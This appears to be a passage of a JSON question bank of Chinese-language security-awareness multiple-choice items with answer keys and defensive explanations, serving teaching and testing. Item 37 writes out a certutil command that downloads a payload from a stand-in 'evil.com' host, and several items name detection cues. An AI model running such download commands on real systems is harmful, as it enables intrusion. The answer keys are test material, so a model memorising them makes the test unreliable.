          "label": "D",
          "text": "OneDrive 個人免費版"
        }
      ],
      "answer": "A",
      "analysis": "Microsoft Intune 是雲端型端點管理 (UEM) 服務，負責管理遠端工作者的電腦與行動裝置，支援合規政策、條件式存取與遠端安全抹除。",
      "detailedExplanation": {
        "keyConcept": "現代端點管理 (Modern Endpoint Management) 與 Intune",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "傳統 GPO 依賴同仁連線至地端 Active Directory 網域控制站，Intune 透過網際網路即時推播安全原則與軟體更新，支援零信任隨處辦公架構。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Intune 是企業行動力與安全性 (EMS) 核心。(B) 為資料庫軟體。(C) 為影片剪輯軟體。(D) 為個人雲端硬碟。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在推動同仁遠距居家辦公或外部差旅時，依賴 Intune 確保設備符合資安基準。"
          }
        ]
      }
    },
    {
      "id": 21,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "社交工程防護",
      "stem": "攻擊者常在釣魚郵件中使用外觀極為相似的非英文字母（例如西里爾字母 'а' 代替拉丁字母 'a'）偽造知名金融機構網域名稱，此種攻擊手法稱作什麼？",
      "options": [
        {
          "label": "A",
          "text": "同形異義字攻擊 (IDN Homograph Attack)"
        },
        {
          "label": "B",
          "text": "SQL 注入攻擊 (SQL Injection)"
        },
        {
          "label": "C",
          "text": "重播攻擊 (Replay Attack)"
        },
        {
          "label": "D",
          "text": "ARP 欺騙 (ARP Spoofing)"
        }
      ],
      "answer": "A",
      "analysis": "同形異義字攻擊利用國際化網域名稱 (IDN) 的字元視覺相似性混淆使用者，瀏覽器轉換後通常呈現為 Punycode (如 xn--...) 格式。",
      "detailedExplanation": {
        "keyConcept": "IDN Homograph Attack 原理與防範",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "攻擊者註冊外觀難以肉眼分辨的網域，藉此欺騙使用者點擊釣魚連結並輸入帳密。新版瀏覽器與郵件安全閘道 (SEG) 能將可疑 IDN 轉換為 Punycode 示警。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，同形異義字攻擊。(B) 針對資料庫查詢。(C) 攔截合法封包後重複發送。(D) 區域網路二層位址欺騙。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所的電子郵件安全閘道必須設定 Punycode 檢查與相似網域 (Typosquatting) 阻擋規則。"
          }
        ]
      }
    },
    {
      "id": 22,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "社交工程防護",
      "stem": "在電子郵件防護機制中，若企業希望確保收件伺服器嚴格阻擋並丟棄任何未通過 SPF 或 DKIM 驗證的偽造來源郵件，應在 DNS 的 DMARC 紀錄中設定哪一種原則（Policy）？",
      "options": [
        {
          "label": "A",
          "text": "p=none"
        },
        {
          "label": "B",
          "text": "p=quarantine"
        },
        {
          "label": "C",
          "text": "p=reject"
        },
        {
          "label": "D",
          "text": "p=allow"
        }
      ],
      "answer": "C",
      "analysis": "DMARC 政策中，p=none 僅回報不處置；p=quarantine 移至垃圾郵件箱；p=reject 則強制收件端直接退信拒收，達到最高等級防冒用效果。",
      "detailedExplanation": {
        "keyConcept": "DMARC 電子郵件防偽政策解析",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "DMARC (Domain-based Message Authentication, Reporting, and Conformance) 結合 SPF 與 DKIM。設定 p=reject 能徹底防止外部攻擊者冒用集保公司網域名稱發送釣魚詐騙信件。"
          },
          {
            "title": "選項辨析",
            "content": "(A) p=none 僅監控。(B) p=quarantine 隔離至垃圾箱。(C) 正確，直接拒收。(D) 無此標準值。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所官方對外網域均已配置 DMARC p=reject，保護客戶免於遭受假冒集保名義之社交工程釣魚。"
          }
        ]
      }
    },
    {
      "id": 23,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "惡意程式防護",
      "stem": "針對來自網際網路下載或郵件附件的 Office 巨集檔案，微軟在 Windows 系統中預設利用哪一項機制標記來源為不可信，並預設封鎖 VBA 巨集直接執行？",
      "options": [
        {
          "label": "A",
          "text": "Web 標記 (Mark of the Web, MOTW，利用 Zone.Identifier NTFS 替代資料串流 ADS)"
        },
        {
          "label": "B",
          "text": "Windows Media Player 播放清單"
        },
        {
          "label": "C",
          "text": "本機 hosts 檔案解析"
        },
        {
          "label": "D",
          "text": "磁碟重組工具 (Defrag)"
        }
      ],
      "answer": "A",
      "analysis": "從網路下載檔案時，瀏覽器會自動為檔案添加 Zone.Identifier:3 (Internet Zone) 的 NTFS ADS，微軟 Office 偵測到此 MOTW 標記時會強制封鎖巨集。",
      "detailedExplanation": {
        "keyConcept": "Mark of the Web (MOTW) 機制與巨集防護",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "過去勒索病毒常透過惡意 Excel/Word 巨集傳播。微軟自 2022 年起預設封鎖帶有 MOTW 標記的 Office 檔案執行巨集，阻斷重大攻擊入口。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Zone.Identifier NTFS ADS 是 MOTW 的實現基礎。(B)(C)(D) 與下載來源安全標記無關。"
          },
          {
            "title": "集保實務連結",
            "content": "OA 維運人員應定期檢查 GPO，確保所有終端均未勾選「信任未受保護的巨集」，維持最高防護級別。"
          }
        ]
      }
    },
    {
      "id": 24,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "勒索軟體防禦",
      "stem": "近年勒索軟體集團除將受害者企業端點及伺服器資料加密外，更在加密前先竊取機密資料，若不付贖金即威脅將個資或業務機密公諸於世，此種攻擊型態稱作什麼？",
      "options": [
        {
          "label": "A",
          "text": "單一加密勒索"
        },
        {
          "label": "B",
          "text": "雙重勒索 (Double Extortion)"
        },
        {
          "label": "C",
          "text": "邏輯炸彈 (Logic Bomb)"
        },
        {
          "label": "D",
          "text": "引導區病毒 (Boot Sector Virus)"
        }
      ],
      "answer": "B",
      "analysis": "雙重勒索結合了「資料加密」與「資料外洩勒索」，即使受害單位有健全的離線備份能還原系統，仍面臨商譽毀損與高額法規個資罰款壓力。",
      "detailedExplanation": {
        "keyConcept": "雙重勒索與多重勒索趨勢",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "傳統備份策略無法對抗外洩威脅，防禦勒索軟體必須延伸至端點外洩防護 (DLP)、微切分 (Micro-segmentation) 與限制未授權外部連線 (Egress Filtering)。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 僅加密。(B) 正確，資料加密 + 外洩威脅即雙重勒索。(C) 特定條件觸發的破壞代碼。(D) 古老磁區感染病毒。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所必須建置端點 DLP 與對外異常大流量流量告警，防止機敏投資人名冊遭到勒索團體竊取。"
          }
        ]
      }
    },
    {
      "id": 25,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "APT 攻擊防護",
      "stem": "在國際知名資安威脅框架 MITRE ATT&CK 中，描述攻擊者為了達成特定階段目標所採取的「攻擊戰術（Tactics）」共有幾大類（依據 Enterprise Matrix）？",
      "options": [
        {
          "label": "A",
          "text": "3 大類"
        },
        {
          "label": "B",
          "text": "14 大類 (如 Initial Access, Execution, Persistence, Defense Evasion, Lateral Movement 等)"
        },
        {
          "label": "C",
          "text": "50 大類"
        },
        {
          "label": "D",
          "text": "僅 1 類"
        }
      ],
      "answer": "B",
      "analysis": "MITRE ATT&CK for Enterprise 定義了 14 項戰術（從偵察 Reconnaissance、資源開發、初始存取到最終衝擊 Impact），為資安人員提供標準威脅語言。",
      "detailedExplanation": {
        "keyConcept": "MITRE ATT&CK 框架架構",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "戰術 (Tactics) 回答「Why (攻擊目的)」，技術 (Techniques) 回答「How (攻擊手法)」，程序 (Procedures) 是具體實施方式 (TTPs)。"
          },
          {
            "title": "選項辨析",
            "content": "(A)(C)(D) 數字均不符。(B) 正確，Enterprise 矩陣包含 14 項核心戰術。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安團隊在分析 EDR 偵測事件時，統一對標 ATT&CK 戰術與技術編號，加速威脅評估。"
          }
        ]
      }
    },
    {
      "id": 26,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "橫向移動防禦",
      "stem": "攻擊者在取得 Windows 本機管理員權限後，不需破解密碼明文，直接利用記憶體中傾印出的 NTLM 雜湊值向其他主機進行身分認證的攻擊手法稱作什麼？",
      "options": [
        {
          "label": "A",
          "text": "雜湊傳遞攻擊 (Pass-the-Hash, PtH)"
        },
        {
          "label": "B",
          "text": "SYN Flood 攻擊"
        },
        {
          "label": "C",
          "text": "跨站偽造請求 (CSRF)"
        },
        {
          "label": "D",
          "text": "中間人攻擊 (MitM)"
        }
      ],
      "answer": "A",
      "analysis": "Pass-the-Hash (PtH) 利用 NTLM 驗證協議不需明文密碼的弱點，直接重放 NTLM Hash 登入其他共用相同管理員密碼的電腦，達成橫向移動。",
      "detailedExplanation": {
        "keyConcept": "Pass-the-Hash (PtH) 原理與 LAPS 防禦",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "防禦 PtH 最有效的方法是部署 Windows LAPS 讓每台主機擁有隨機且不同的本機 Administrator 密碼，並限制網域系統管理員在一般 OA 端點登入。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Pass-the-Hash。(B) 網路層阻斷服務。(C) Web 前端漏洞。(D) 流量竊聽篡改。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所已全面導入 LAPS 並停用不必要的 NTLM，阻斷內部橫向擴散管道。"
          }
        ]
      }
    },
    {
      "id": 27,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "橫向移動防禦",
      "stem": "在 Active Directory Kerberos 環境中，攻擊者竊取合法使用者的 TGT (Ticket Granting Ticket) 票據並注入自己的連線工作階段，藉此冒充該身分存取其他資源的攻擊手法稱作？",
      "options": [
        {
          "label": "A",
          "text": "Pass-the-Ticket (PtT)"
        },
        {
          "label": "B",
          "text": "DNS 毒化 (DNS Cache Poisoning)"
        },
        {
          "label": "C",
          "text": "SQL Blind Injection"
        },
        {
          "label": "D",
          "text": "跨站腳本 (XSS)"
        }
      ],
      "answer": "A",
      "analysis": "Pass-the-Ticket (PtT) 利用 Kerberos 票據在記憶體中的快取，攻擊者匯出 .kirbi 票據後注入記憶體，即可在票據有效期內橫向移動且不需帳密驗證。",
      "detailedExplanation": {
        "keyConcept": "Kerberos Pass-the-Ticket 與票據安全",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "微軟 Credential Guard 與 Protected Users 安全性群組能限制 Kerberos 票據快取與委派，降低 TGT 遭提取冒用的風險。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Pass-the-Ticket。(B) 網域名稱快取偽造。(C)(D) 屬於應用層網頁漏洞。"
          },
          {
            "title": "集保實務連結",
            "content": "集保的 Windows 伺服器已全面開啟 Credential Guard，以硬體虛擬化 (VBS) 保護 Kerberos 金鑰與票據。"
          }
        ]
      }
    },
    {
      "id": 28,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "橫向移動防禦",
      "stem": "Sysinternals 的 PsExec 或 Windows 內建的 WMI (wmic / winrm) 常被攻擊者利用於內網發動遠端指令執行。下列哪一項不是典型的防禦或限制手段？",
      "options": [
        {
          "label": "A",
          "text": "在主機防火牆限制 SMB (TCP 445) 與 WinRM (TCP 5985/5986) 僅能由特權管理網段發起連線"
        },
        {
          "label": "B",
          "text": "全面開放所有 OA 個人電腦之間互連 TCP 445 與 3389，不做任何防火牆隔離"
        },
        {
          "label": "C",
          "text": "利用 EDR 偵測從未預期的非系統帳號呼叫 PSEXESVC.exe 或 wmiprvse.exe 衍生 cmd/powershell"
        },
        {
          "label": "D",
          "text": "落實微切分（Micro-segmentation），禁止 OA 用戶端之間任意彼此點對點 (Peer-to-Peer) 通訊"
        }
      ],
      "answer": "B",
      "analysis": "開放所有端點互相連線等於將內網敞開，攻擊者一旦攻破一台 OA 即可肆意擴散；正確做法是實施用戶端隔離（Client Isolation）。",
      "detailedExplanation": {
        "keyConcept": "內網橫向移動工具與微切分防禦",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "用戶端之間絕大部分業務無需彼此直連，封鎖 OA 端點間的 445/3389 埠能直接廢除 PsExec 與遠端桌面的橫向傳播能力。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確防禦做法。(B) 錯誤且危險的做法，此即本題所選。(C) EDR 監控行為。(D) 微切分標準架構。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所辦公環境交換器全面啟用 Private VLAN 與防火牆阻隔，禁止個人電腦互相連線。"
          }
        ]
      }
    },
    {
      "id": 29,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "APT 攻擊防護",
      "stem": "攻擊者將機密資料或 C2 惡意控制指令編碼嵌入至 DNS 查詢請求的子網域名稱中（例如 data.malicious-domain.com），藉以穿透企業防火牆的手法稱為？",
      "options": [
        {
          "label": "A",
          "text": "DNS 通道穿透 (DNS Tunneling)"
        },
        {
          "label": "B",
          "text": "DNS 區域轉移 (DNS Zone Transfer)"
        },
        {
          "label": "C",
          "text": "ICMP Ping of Death"
        },
        {
          "label": "D",
          "text": "Slowloris 慢速阻斷攻擊"
        }
      ],
      "answer": "A",
      "analysis": "DNS 通道技術利用企業通常允許端點向外查詢 DNS (UDP 53) 的特性，將惡意負載或資料外洩內容隱藏於合法 DNS 封包中。",
      "detailedExplanation": {
        "keyConcept": "DNS Tunneling 攻擊特徵與監控",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "特徵包含：超長子網域名稱、高熵值 (High Entropy) 隨機字串、大量非典型 TXT/NULL 查詢、單一網域畸高查詢次數。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，DNS Tunneling。(B) DNS 伺服器間同步紀錄之合法指令。(C) 舊式超大 ICMP 溢位攻擊。(D) HTTP 連線耗盡 DoS。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在內部 DNS 轉送站部署 DNS 威脅防禦與長度熵值過濾系統，即時攔截 DNS 通道外洩。"
          }
        ]
      }
    },
    {
      "id": 30,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "惡意程式防護",
      "stem": "攻擊者將惡意動態連結庫（DLL）命名為合法應用程式常載入的名稱，並放置在與該合法程式相同的目錄中，藉以騙取系統優先載入惡意代碼的手法為？",
      "options": [
        {
          "label": "A",
          "text": "DLL 側載與搜尋順序劫持 (DLL Side-Loading / DLL Search Order Hijacking)"
        },
        {
          "label": "B",
          "text": "SQL 堆疊注入"
        },
        {
          "label": "C",
          "text": "越獄 (Jailbreaking)"
        },
        {
          "label": "D",
          "text": "重送攻擊 (Replay Attack)"
        }
      ],
      "answer": "A",
      "analysis": "Windows 載入 DLL 時若未指定絕對路徑或受保護目錄，預設會先搜尋應用程式當前工作目錄，攻擊者常利用經微軟合法簽章的執行檔側載未知惡意 DLL 以繞過防毒。",
      "detailedExplanation": {
        "keyConcept": "DLL 搜尋順序劫持原理",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "防禦手段包括：啟用安全 DLL 搜尋模式 (Safe DLL Search Mode)、強制開啟已驗證應用程式控制 (WDAC) 以及限制一般使用者對程式目錄的寫入權限。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，DLL Side-Loading。(B) 資料庫漏洞。(C) 行動裝置解除原廠權限。(D) 網路認證重放。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所系統標準化安裝目錄均撤銷一般 OA 使用者之寫入權限，杜絕 DLL 替換側載。"
          }
        ]
      }
    },
    {
      "id": 31,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "社交工程防護",
      "stem": "攻擊者偽裝為公司執行長、財務主管或長期合作之供應商，寄發高度客製化的緊急付款或變更受款帳號通知信件，誘導出納人員匯款的詐欺手法稱為？",
      "options": [
        {
          "label": "A",
          "text": "商業電子郵件詐騙 (Business Email Compromise, BEC)"
        },
        {
          "label": "B",
          "text": "跨站腳本 (XSS)"
        },
        {
          "label": "C",
          "text": "Zero-Day Exploit"
        },
        {
          "label": "D",
          "text": "SYN Flood"
        }
      ],
      "answer": "A",
      "analysis": "BEC 是專門針對企業財務與高層主管的社交工程欺詐，通常不帶惡意附件或木馬，純粹利用權威施壓與心理詐欺，需搭配雙人雙覆核機制防範。",
      "detailedExplanation": {
        "keyConcept": "商業郵件詐騙 (BEC) 防範措施",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "技術防禦（SPF/DKIM/DMARC、外部郵件警語標籤）必須搭配內部嚴謹的線下照會確認機制（如致電官方登記電話雙重查證帳號）。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，BEC。(B) 網頁漏洞。(C) 未知弱點攻擊。(D) 阻斷服務攻擊。"
          },
          {
            "title": "集保實務連結",
            "content": "集保涉及龐大資金調度與股務撥轉，財務作業一律落實嚴格的線下實質查證與多人簽核，杜絕 BEC 詐騙。"
          }
        ]
      }
    },
    {
      "id": 32,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "惡意程式分析",
      "stem": "惡意程式為逃避動態分析沙箱（Sandbox）的偵測，常使用「防沙箱（Anti-Sandbox）與防虛擬機技術」，下列何者不屬於常見的避偵測手法？",
      "options": [
        {
          "label": "A",
          "text": "檢查系統睡眠時間（呼叫 Sleep API），若發現時間被沙箱加速快轉則立即終止執行"
        },
        {
          "label": "B",
          "text": "主動向微軟官方網站自動上傳自己的原始程式碼進行公開認證"
        },
        {
          "label": "C",
          "text": "檢查主機 CPU 核心數、RAM 容量與螢幕解析度，若過小則判定為自動化沙箱"
        },
        {
          "label": "D",
          "text": "檢查是否存在滑鼠移動軌跡或鍵盤輸入等真實人機互動行為"
        }
      ],
      "answer": "B",
      "analysis": "惡意程式作者千方百計隱匿程式碼，絕不可能主動將原始碼公開交由微軟審查。",
      "detailedExplanation": {
        "keyConcept": "惡意程式逃避沙箱 (Evasion Techniques) 手法",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "進階沙箱具備反反虛擬機技術，包含模擬真實滑鼠軌跡、掛鉤 Sleep API 使時間真實流逝、配置多核 CPU 與真實硬碟空間。"
          },
          {
            "title": "選項辨析",
            "content": "(A)(C)(D) 均為常見逃避偵測手法。(B) 荒謬選項，攻擊者不會公開源碼。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安團隊在分析未知樣本時，會採用具備抗逃逸機制的深度沙箱或真實實體隔離機進行分析。"
          }
        ]
      }
    },
    {
      "id": 33,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "惡意程式防護",
      "stem": "當 OA 辦公同仁的電腦無故出現風扇持續高速運轉、CPU 或 GPU 使用率長時間高達 100%，且系統連線至特定未知境外 IP 之 Stratum 協定通訊埠（如 3333, 4444, 14444），最可能感染下列何者？",
      "options": [
        {
          "label": "A",
          "text": "挖礦木馬 (Cryptominer)"
        },
        {
          "label": "B",
          "text": "印表機卡紙故障"
        },
        {
          "label": "C",
          "text": "作業系統正常休眠"
        },
        {
          "label": "D",
          "text": "螢幕保護程式"
        }
      ],
      "answer": "A",
      "analysis": "挖礦程式利用受害者端點的運算算力挖掘加密貨幣，Stratum 是主流礦池標準通訊協定，EDR 與防火牆應建立特徵阻斷。",
      "detailedExplanation": {
        "keyConcept": "挖礦惡意程式行為特徵",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "端點資安可透過限制未經授權的礦池域名 (如 SupportXMR, MiningPoolHub) 及監控 powershell/cmd 呼叫 xmrig 等開源挖礦軟體快速定位受害主機。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，挖礦木馬典型特徵。(B)(C)(D) 與高 CPU 運算及 Stratum 連線無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保 OA 端點全面封鎖外網礦池連接，並對持續異常高運算負載觸發自動化 EDR 告警。"
          }
        ]
      }
    },
    {
      "id": 34,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "APT 攻擊防護",
      "stem": "2020 年發生的 SolarWinds Orion 供應鏈攻擊事件中，俄羅斯國家級駭客組織將後門代碼（SUNBURST）植入於下列哪一環節，導致上萬家全球政府與企業受害？",
      "options": [
        {
          "label": "A",
          "text": "原廠官方軟體建置與數位簽章發布流程（軟體供應鏈核心）"
        },
        {
          "label": "B",
          "text": "員工個人家用 Wi-Fi 路由器預設密碼"
        },
        {
          "label": "C",
          "text": "辦公室影印機的紙匣感應器"
        },
        {
          "label": "D",
          "text": "微軟官方 Windows 10 光碟外包裝塑膠膜"
        }
      ],
      "answer": "A",
      "analysis": "攻擊者入侵 SolarWinds 開發與編譯環境，在合法軟體更新發行前注入惡意代碼並完成官方數位簽章，使得所有信任該廠商更新的客戶全部中招。",
      "detailedExplanation": {
        "keyConcept": "軟體供應鏈安全 (Software Supply Chain Security)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "此事件促使全球資安重視軟體物料清單 (SBOM, Software Bill of Materials)、開源套件完整性檢驗與第三方廠商資安風險評鑑。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，合法建置與簽章發布環節遭到污染。(B)(C)(D) 與 SolarWinds 事件本質無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所依金管會指示嚴格要求核心系統軟體供應商提供 SBOM，並落實更新發布前之資安隔離測試。"
          }
        ]
      }
    },
    {
      "id": 35,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "惡意程式防護",
      "stem": "在 Windows 系統中，惡意程式為確保在電腦重新開機後仍能自動執行，最常寫入下列哪一個機碼路徑進行「持久化（Persistence）」？",
      "options": [
        {
          "label": "A",
          "text": "HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        },
        {
          "label": "B",
          "text": "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\TimeZoneInformation"
        },
        {
          "label": "C",
          "text": "HKEY_CLASSES_ROOT\\.txt"
        },
        {
          "label": "D",
          "text": "HKEY_CURRENT_USER\\Control Panel\\Desktop\\Colors"
        }
      ],
      "answer": "A",
      "analysis": "CurrentVersion\\Run 與 RunOnce 是 Windows 最經典的開機自動啟動機碼，資安人員進行端點鑑識時必優先清查此路徑。",
      "detailedExplanation": {
        "keyConcept": "Windows 持久化機碼與鑑識",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "除 Run 機碼外，攻擊者亦常利用排程工作 (schtasks)、WMI Event Subscription、服務 (Services) 或 Winlogon 擴充實現持久化。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，經典開機自動執行機碼。(B) 時區資訊。(C) 純文字檔關聯。(D) 桌面顏色配置。"
          },
          {
            "title": "集保實務連結",
            "content": "EDR 代理程式會即時監控 Run/RunOnce 機碼之任何變更，未經核可的程式寫入即刻告警。"
          }
        ]
      }
    },
    {
      "id": 36,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "惡意程式防護",
      "stem": "在進階 APT 攻擊中，攻擊者常利用 WMI 的哪一項原生機制實現「無檔案（Fileless）且無常駐行程」的無痕持久化開機觸發？",
      "options": [
        {
          "label": "A",
          "text": "WMI 事件訂閱 (WMI Event Subscription: __EventFilter, __EventConsumer, __FilterToConsumerBinding)"
        },
        {
          "label": "B",
          "text": "Windows 螢幕小鍵盤"
        },
        {
          "label": "C",
          "text": "檔案歷程記錄備份"
        },
        {
          "label": "D",
          "text": "計算機程式"
        }
      ],
      "answer": "A",
      "analysis": "WMI 事件訂閱將事件觸發條件（Filter）與執行動作（Consumer）保存在 WMI 儲存庫 (OBJECTS.DATA) 中，無獨立檔案落盤，重開機自動由 WMI 服務執行。",
      "detailedExplanation": {
        "keyConcept": "WMI Event Subscription 攻擊與調查",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "調查時可使用 PowerShell 指令 `Get-CimInstance -Namespace root\\subscription -ClassName __EventFilter` 清查惡意訂閱。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，WMI 事件訂閱是經典高階持久化手法。(B)(C)(D) 無此功能。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安維運每日自動執行 PowerShell 腳本，稽核所有伺服器與端點的 WMI 訂閱清單。"
          }
        ]
      }
    },
    {
      "id": 37,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "攻擊手法防禦",
      "stem": "微軟內建工具 `certutil.exe` 原本用於管理證書，但攻擊者經常在命令列輸入下列哪一組參數，將其作為 LOLBins 工具從遠端外部網站下載惡意後門？",
      "options": [
        {
          "label": "A",
          "text": "certutil.exe -urlcache -split -f http://evil.com/payload.exe"
        },
        {
          "label": "B",
          "text": "certutil.exe -ping 127.0.0.1"
        },
        {
          "label": "C",
          "text": "certutil.exe -backupdb c:\\backup"
        },
        {
          "label": "D",
          "text": "certutil.exe -shutdown"
        }
      ],
      "answer": "A",
      "analysis": "certutil 具備快取外部 URL 憑證之功能，參數 `-urlcache -split -f` 允許其下載任意檔案，常被濫用於防毒繞過。",
      "detailedExplanation": {
        "keyConcept": "Certutil LOLBins 濫用與指令列監控",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "防禦此手法的標準做法是：在 EDR 與 SIEM 建立命令列稽核（Event ID 4688 / Sysmon Event ID 1），一旦偵測到 certutil 帶有 urlcache 參數即自動阻斷。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，標準攻擊下載語法。(B)(C)(D) 非下載參數。"
          },
          {
            "title": "集保實務連結",
            "content": "集保的端點安全原則已全面禁止一般 OA 使用者執行帶有遠端 URL 之 certutil 命令。"
          }
        ]
      }
    },
    {
      "id": 38,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "攻擊手法防禦",
      "stem": "資安人員在檢視可疑端點日誌時，發現一條 PowerShell 執行指令包含 `-EncodedCommand` 或 `-enc` 參數，後面跟隨一長串 Base64 字元。攻擊者此舉主要目的為何？",
      "options": [
        {
          "label": "A",
          "text": "提升 PowerShell 腳本的運算效能達 10 倍以上"
        },
        {
          "label": "B",
          "text": "對惡意指令與腳本代碼進行混淆（Obfuscation），規避簡單的明文字串過濾與特徵碼比對"
        },
        {
          "label": "C",
          "text": "向微軟雲端註冊合法購買之作業系統正版金鑰"
        },
        {
          "label": "D",
          "text": "修復硬碟上的壞軌與遺失磁區"
        }
      ],
      "answer": "B",
      "analysis": "Base64 編碼能將包含引號、變數與複雜邏輯的惡意腳本壓縮為單一字串，躲避簡易防毒關鍵字過濾，但無法阻擋 PowerShell 腳本區塊日誌 (Event ID 4104)。",
      "detailedExplanation": {
        "keyConcept": "PowerShell 混淆與解碼鑑識",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "資安人員可利用 `[System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($encoded))` 還原其真實執行的惡意代碼。"
          },
          {
            "title": "選項辨析",
            "content": "(A) Base64 編碼不會提升效能。(B) 正確，混淆代碼以躲避特徵偵測。(C)(D) 與系統功能無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所啟用 PowerShell 深度日誌記錄 (Script Block Logging)，解碼後的原始腳本無所遁形。"
          }
        ]
      }
    },
    {
      "id": 39,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "身分鑑別安全",
      "stem": "攻擊者不針對單一帳號連續嘗試幾十次密碼（以免觸發帳號鎖定原則），而是針對全公司成千上萬個帳號，使用少數幾組常見弱密碼（如 Welcome2026!）各嘗試一次，此種攻擊稱為？",
      "options": [
        {
          "label": "A",
          "text": "暴力破解 (Brute-Force Attack)"
        },
        {
          "label": "B",
          "text": "密碼噴灑 (Password Spraying)"
        },
        {
          "label": "C",
          "text": "SQL 注入攻擊"
        },
        {
          "label": "D",
          "text": "實體社交工程破門"
        }
      ],
      "answer": "B",
      "analysis": "密碼噴灑（Password Spraying）專門繞過「帳號鎖定臨界值（Account Lockout Threshold）」，極具隱蔽性，需倚賴智慧身分防護 (Identity Protection) 偵測。",
      "detailedExplanation": {
        "keyConcept": "Password Spraying 原理與智慧偵測",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "防禦密碼噴灑的最佳手段是全面啟用多因子認證 (MFA)、無密碼登入 (FIDO2) 以及禁止使用常見弱密碼（Azure AD 密碼保護 / 自訂封鎖清單）。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 傳統暴力破解對單一帳號持續嘗試，易導致帳號鎖定。(B) 正確，橫向橫掃多個帳號。(C)(D) 與帳密噴灑無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保網域啟用 Microsoft Entra ID 智慧鎖定 (Smart Lockout)，能精準封鎖惡意來源 IP 而不鎖定合法同仁帳戶。"
          }
        ]
      }
    },
    {
      "id": 40,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "勒索軟體防禦",
      "stem": "現代成熟勒索軟體在加密受害者端點硬碟檔案時，通常採用「混合式加密（Hybrid Encryption）」架構，其背後之技術設計考量為何？",
      "options": [
        {
          "label": "A",
          "text": "用對稱金鑰（如 AES-256）快速加密大量大型檔案，再以攻擊者的非對稱公鑰（如 RSA-2048）加密該對稱金鑰，兼顧加密速度與非對稱密鑰安全性"
        },
        {
          "label": "B",
          "text": "純粹為了增加程式碼檔案體積，讓硬碟塞滿無效資料"
        },
        {
          "label": "C",
          "text": "因為非對稱加密演算法執行速度比對稱加密快 1000 倍"
        },
        {
          "label": "D",
          "text": "避免使用任何數學公式以節省 CPU 電量"
        }
      ],
